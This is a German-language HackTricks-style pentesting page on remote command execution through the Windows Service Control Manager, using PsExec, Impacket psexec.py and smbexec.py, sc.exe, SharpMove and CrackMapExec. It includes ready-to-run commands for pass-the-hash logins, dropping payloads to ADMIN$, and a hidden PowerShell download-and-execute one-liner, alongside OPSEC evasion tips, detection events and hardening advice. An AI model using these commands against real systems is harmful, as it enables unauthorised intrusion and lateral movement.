# <span class="translation-source-anchor" id="remote-service-execution-psexec-winexec-scexec-smbexec-scmexec"></span>Remote-Ausführung von Diensten (PsExec, WinExec, ScExec, SMBExec, SCMExec)

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="how-do-they-work"></span>Wie funktionieren sie?

Diese Techniken missbrauchen den Windows-Dienststeuerungs-Manager (SCM) über SMB/RPC aus der Ferne, um Befehle auf einem Zielhost auszuführen. Das Service Control Manager Remote Protocol (SCMR) ist die RPC-basierte Schnittstelle zum Konfigurieren und Steuern von Windows-Diensten auf einem Remotecomputer. Mit ausreichenden Berechtigungen kann ein Operator einen Dienst erstellen oder neu konfigurieren, dessen Binärpfad einen Befehl enthält, und diesen Dienst anschließend starten, um ihn remote auszuführen.<sup>[[5]](#references)</sup> Der übliche Ablauf ist:

1. Authentifizieren Sie sich über SMB/RPC (TCP/445) am Ziel; greifen Sie auf die ADMIN$-Freigabe zu, wenn die verwendete Variante dort eine Datei bereitstellen oder Ausgaben abrufen muss.
2. Kopieren Sie eine ausführbare Datei oder geben Sie eine LOLBAS-Befehlszeile an, die der Dienst ausführen soll.
3. Erstellen Sie remote über SCM (MS-SCMR über \PIPE\svcctl) einen Dienst, der auf diesen Befehl oder diese Binärdatei verweist.
4. Starten Sie den Dienst, um die Payload auszuführen, und erfassen Sie optional stdin/stdout über eine benannte Pipe.
5. Beenden Sie den Dienst und räumen Sie auf (löschen Sie den Dienst und alle abgelegten Binärdateien).

Requirements/prereqs:
- Lokaler Administrator auf dem Ziel (SeCreateServicePrivilege) oder explizite Berechtigungen zum Erstellen von Diensten auf dem Ziel.
- SMB (445) ist erreichbar und die Remoteverwaltung von Diensten ist durch die Hostfirewall zugelassen; ADMIN$ muss für Varianten verfügbar sein, die darüber eine Datei bereitstellen oder Ausgaben abrufen.
- UAC-Remoteeinschränkungen: Bei lokalen Konten kann die Tokenfilterung Administratorzugriffe über das Netzwerk blockieren, sofern nicht das integrierte Administratorkonto oder LocalAccountTokenFilterPolicy=1 verwendet wird.
- Kerberos vs. NTLM: Bei Verwendung eines Hostnamens/FQDN wird Kerberos aktiviert; bei einer Verbindung über die IP-Adresse wird häufig auf NTLM zurückgegriffen (was in gehärteten Umgebungen blockiert sein kann).

Wenn kein Dienstkonto angegeben ist, verwendet `CreateService` `LocalSystem`, das über umfangreiche lokale Berechtigungen verfügt. Das erklärt die schwerwiegenden Auswirkungen einer erfolgreichen SCM-Ausführung. Sie deaktiviert UAC oder Microsoft Defender nicht automatisch: Der Aufrufer benötigt weiterhin Rechte für den Remotezugriff auf SCM, und Endpunktkontrollen können den Dienst oder die Payload überprüfen oder blockieren.<sup>[[7]](#references)</sup><sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="manual-scexecwinexec-via-scexe"></span>Manuelles ScExec/WinExec über sc.exe

Im Folgenden wird eine minimale Vorgehensweise zum Erstellen eines Dienstes gezeigt. Das Dienstabbild kann eine abgelegte EXE-Datei oder ein LOLBAS wie cmd.exe oder powershell.exe sein.

```cmd
:: Execute a one-liner without dropping a binary
sc.exe \\TARGET create HTSvc binPath= "cmd.exe /c whoami > C:\\Windows\\Temp\\o.txt" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc

:: Drop a payload to ADMIN$ and execute it (example path)
copy payload.exe \\TARGET\ADMIN$\Temp\payload.exe
sc.exe \\TARGET create HTSvc binPath= "C:\\Windows\\Temp\\payload.exe" start= demand
sc.exe \\TARGET start HTSvc
sc.exe \\TARGET delete HTSvc
```

Notes:
- Beim Starten einer EXE-Datei, die kein Dienst ist, ist mit einem Timeoutfehler zu rechnen; die Ausführung findet trotzdem statt.
- Um die OPSEC-Freundlichkeit zu erhöhen, sollten dateilose Befehle (cmd /c, powershell -enc) bevorzugt oder abgelegte Artefakte gelöscht werden.

Weitere detaillierte Schritte finden Sie unter: https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="tooling-and-examples"></span>Tools und Beispiele

### <span class="translation-source-anchor" id="sysinternals-psexecexe"></span>PsExec.exe von Sysinternals

- Klassisches Admin-Tool, das SMB verwendet, um PSEXESVC.exe in ADMIN$ abzulegen, einen temporären Dienst installiert (Standardname PSEXESVC) und die Ein-/Ausgabe über benannte Pipes weiterleitet.
- Beispielverwendungen:<sup>[[1]](#references)</sup>

```cmd
:: Interactive SYSTEM shell on remote host
PsExec64.exe -accepteula \\HOST -s -i cmd.exe

:: Run a command as a specific domain user
PsExec64.exe -accepteula \\HOST -u DOMAIN\user -p 'Passw0rd!' cmd.exe /c whoami /all

:: Customize the service name for OPSEC (-r)
PsExec64.exe -accepteula \\HOST -r WinSvc$ -s cmd.exe /c ipconfig
```

- Du kannst es direkt über WebDAV von Sysinternals Live starten:

```cmd
\\live.sysinternals.com\tools\PsExec64.exe -accepteula \\HOST -s cmd.exe /c whoami
```

OPSEC
- Hinterlässt Ereignisse zur Installation/Deinstallation des Dienstes (Dienstname ist häufig PSEXESVC, sofern nicht -r verwendet wird) und erstellt während der Ausführung C:\Windows\PSEXESVC.exe.

### <span class="translation-source-anchor" id="impacket-psexecpy-psexec-like"></span>Impacket psexec.py (PsExec-ähnlich)

- Verwendet einen eingebetteten RemCom-ähnlichen Dienst. Legt über ADMIN$ eine temporäre Dienst-Binärdatei ab (üblicherweise mit zufälligem Namen), erstellt einen Dienst (Standardname häufig RemComSvc) und leitet die Ein-/Ausgabe über eine benannte Pipe weiter.

```bash
# Password auth
psexec.py DOMAIN/user:Password@HOST cmd.exe

# Pass-the-Hash
psexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST cmd.exe

# Kerberos (use tickets in KRB5CCNAME)
psexec.py -k -no-pass -dc-ip 10.0.0.10 DOMAIN/user@host.domain.local cmd.exe

# Change service name and output encoding
psexec.py -service-name HTSvc -codec utf-8 DOMAIN/user:Password@HOST powershell -nop -w hidden -c "iwr http://10.10.10.1/a.ps1|iex"
```

Unter Kali befinden sich die Impacket-Beispiele möglicherweise unter `/usr/share/doc/python3-impacket/examples/`. Wenn kein Passwort angegeben wird, fordert das Tool zur Eingabe auf. Impackets `-k` fordert Kerberos-Authentifizierung statt NTLM an und verwendet üblicherweise den aktuellen Anmeldeinformationscache oder angegebene Anmeldedaten.

```bash
#If no password is provided, it will be prompted
./psexec.py [[domain/]username[:password]@]<targetName or address>
./psexec.py -hashes <LM:NT> administrator@10.10.10.103 #Pass-the-Hash
psexec \\192.168.122.66 -u Administrator -p 123456Ww
psexec \\192.168.122.66 -u Administrator -p '<password>' # Sysinternals PsExec password authentication
```

Artefakte
- Temporäre EXE in C:\Windows\ (8 zufällige Zeichen). Der Dienstname lautet standardmäßig RemComSvc, sofern er nicht überschrieben wird.

### Impacket smbexec.py (SMBExec)

- Erstellt einen temporären Dienst, der cmd.exe startet und für die Ein-/Ausgabe eine benannte Pipe verwendet. In der Regel wird keine vollständige EXE-Nutzlast abgelegt; die Befehlsausführung ist halbinteraktiv.

```bash
smbexec.py DOMAIN/user:Password@HOST
smbexec.py -hashes LMHASH:NTHASH DOMAIN/user@HOST
```

### <span class="translation-source-anchor" id="sharplateral-and-sharpmove"></span>SharpLateral und SharpMove

- [SharpLateral](https://github.com/mertdas/SharpLateral) (C#) implementiert mehrere Methoden für laterale Bewegungen, darunter dienstbasierte Ausführung.

```cmd
SharpLateral.exe redexec HOSTNAME C:\\Users\\Administrator\\Desktop\\malware.exe.exe malware.exe ServiceName
```

- [SharpMove](https://github.com/0xthirteen/SharpMove) unterstützt authentifizierte Remoteausführung über SCM und verschiedene weitere Windows-Mechanismen, darunter das Ändern/Erstellen von Diensten.

```cmd
SharpMove.exe action=modsvc computername=remote.host.local command="C:\windows\temp\payload.exe" amsi=true servicename=TestService
SharpMove.exe action=startservice computername=remote.host.local servicename=TestService
```

- Du kannst auch CrackMapExec verwenden, um Befehle über verschiedene Backends auszuführen (psexec/smbexec/wmiexec):

```bash
cme smb HOST -u USER -p PASS -x "whoami" --exec-method psexec
cme smb HOST -u USER -H NTHASH -x "ipconfig /all" --exec-method smbexec
```

#### <span class="translation-source-anchor" id="scmexec-with-sharpmove"></span>SCMExec mit SharpMove

Die SCM-Aktion erstellt einen Dienst namens `WindowsDebug` und verweist auf eine Nutzlast, die bereits auf dem Remotehost vorhanden ist.<sup>[[6]](#references)</sup>

```powershell
SharpMove.exe action=scm computername=remote.host.local command="C:\windows\temp\payload.exe" servicename=WindowsDebug amsi=true
```

## <span class="translation-source-anchor" id="opsec-detection-and-artifacts"></span>OPSEC, Erkennung und Artefakte

Typische Host-/Netzwerk-Artefakte bei der Verwendung von PsExec-ähnlichen Techniken:
- Sicherheitsereignisse 4624 (Anmeldetyp 3) und 4672 (Spezielle Berechtigungen) auf dem Zielsystem für das verwendete Administratorkonto.
- Sicherheitsereignisse 5140/5145 für Dateifreigaben und detaillierte Dateifreigabeereignisse, die den Zugriff auf ADMIN$ sowie das Erstellen/Schreiben von Dienst-Binärdateien zeigen (z. B. PSEXESVC.exe oder eine EXE-Datei mit 8 zufälligen Zeichen).
- **System** -Ereignis 7045 vom Service Control Manager für die Installation eines Dienstes auf dem Zielsystem: Namen wie PSEXESVC, RemComSvc oder benutzerdefinierte Namen (`-r` / `-service-name`). Dies belegt die Installation eines Dienstes, nicht aber, dass dessen Abbild ausgeführt wurde. Korrelieren Sie den Zeitstempel und den Bildpfad mit Prozessereignissen oder, sofern verfügbar, einem passenden Prefetch-Eintrag für das Dienstabbild.<sup>[[4]](#references)</sup>
- Sysmon 1 (Prozess erstellt) für services.exe oder das Dienstabbild, 3 (Netzwerkverbindung), 11 (Datei erstellt) in C:\Windows\, 17/18 (Pipe erstellt/verbunden) für Pipes wie \\.\pipe\psexesvc, \\.\pipe\remcom_* oder zufällige Varianten.
- Registrierungsartefakt für die Sysinternals-EULA: HKCU\Software\Sysinternals\PsExec\EulaAccepted=0x1 auf dem Operator-Host (sofern nicht unterdrückt).

Ansätze für die Suche
- Warnen Sie bei Dienstinstallationen, bei denen der ImagePath cmd.exe /c, powershell.exe oder TEMP-Verzeichnisse enthält.
- Suchen Sie nach Prozesserstellungen, bei denen ParentImage C:\Windows\PSEXESVC.exe ist, oder nach unter services.exe laufenden Prozessen, die als LOCAL SYSTEM Shells ausführen.
- Markieren Sie benannte Pipes, die auf -stdin/-stdout/-stderr enden, oder bekannte Pipe-Namen von PsExec-Klonen.

## <span class="translation-source-anchor" id="troubleshooting-common-failures"></span>Behebung häufiger Fehler
- Zugriff verweigert (5) beim Erstellen von Diensten: keine tatsächlichen lokalen Administratorrechte, UAC-Remoteeinschränkungen für lokale Konten oder Manipulationsschutz der EDR-Lösung für den Dienstbinärpfad.
- `The network path was not found (53)` oder Verbindung zu ADMIN$ nicht möglich: Die Firewall blockiert SMB/RPC oder administrative Freigaben sind deaktiviert.
- Kerberos schlägt fehl, aber NTLM ist blockiert: Stellen Sie eine Verbindung über den Hostnamen/FQDN (nicht die IP-Adresse) her, stellen Sie sicher, dass die SPNs korrekt sind, oder verwenden Sie bei Impacket mit Tickets -k/-no-pass.
- Der Dienststart läuft in einen Timeout, aber die Nutzlast wurde ausgeführt: Das ist zu erwarten, wenn es sich nicht um eine echte Dienstbinärdatei handelt. Leiten Sie die Ausgabe in eine Datei um oder verwenden Sie smbexec für Live-E/A.

## <span class="translation-source-anchor" id="hardening-notes"></span>Hinweise zur Härtung
- Windows 11 24H2 und Windows Server 2025 erfordern standardmäßig SMB-Signierung für ausgehende Verbindungen (und bei Windows 11 auch für eingehende Verbindungen). Dies beeinträchtigt die legitime Verwendung von PsExec mit gültigen Anmeldeinformationen nicht, verhindert jedoch den Missbrauch unsignierter SMB-Relays und kann Geräte beeinträchtigen, die keine Signierung unterstützen.<sup>[[2]](#references)</sup>
- Die neue NTLM-Blockierung für SMB-Clients (Windows 11 24H2/Server 2025) kann den NTLM-Fallback verhindern, wenn eine Verbindung über eine IP-Adresse oder zu Servern ohne Kerberos hergestellt wird. In gehärteten Umgebungen unterbricht dies NTLM-basiertes PsExec/SMBExec. Verwenden Sie Kerberos (Hostname/FQDN) oder konfigurieren Sie Ausnahmen, sofern dies legitim erforderlich ist.<sup>[[2]](#references)</sup>
- Prinzip der geringsten Berechtigung: Beschränken Sie die Mitgliedschaft in der Gruppe der lokalen Administratoren, bevorzugen Sie Just-in-Time-/Just-Enough-Admin, setzen Sie LAPS durch und überwachen bzw. melden Sie Dienstinstallationen mit Ereignis-ID 7045.

## <span class="translation-source-anchor" id="see-also"></span>Siehe auch

- WMI-basierte Remoteausführung (oft stärker dateilos):

{{#ref}}
./wmiexec.md
{{#endref}}

- WinRM-basierte Remoteausführung:

{{#ref}}
./winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [PsExec – Sysinternals | Microsoft Learn](https://learn.microsoft.com/sysinternals/downloads/psexec)
- [2] [SMB-Sicherheitshärtung in Windows Server 2025 und Windows 11](https://techcommunity.microsoft.com/blog/filecab/smb-security-hardening-in-windows-server-2025--windows-11/4226591)
- [3] [Windows-Systeme mit Anmeldedaten übernehmen – Teil 2 (PSExec und Dienste)](https://blog.ropnop.com/using-credentials-to-own-windows-boxes-part-2-psexec-and-services/)
- [4] [Microsoft – Unerwartete Neustarts mithilfe von Systemereignisprotokollen beheben](https://learn.microsoft.com/en-us/troubleshoot/windows-server/performance/troubleshoot-unexpected-reboots-system-event-logs)
- [5] [Microsoft Open Specifications – Übersicht über das Remoteprotokoll des Service Control Managers](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-scmr/d5bd5712-fa64-44bf-9433-3651f6a5ce97)
- [6] [GitHub – SharpMove](https://github.com/0xthirteen/SharpMove)
- [7] [Microsoft Learn – LocalSystem-Konto](https://learn.microsoft.com/en-us/windows/win32/services/localsystem-account)
- [8] [Microsoft Learn – Funktion `CreateService`](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)

{{#include ../../banners/hacktricks-training.md}}
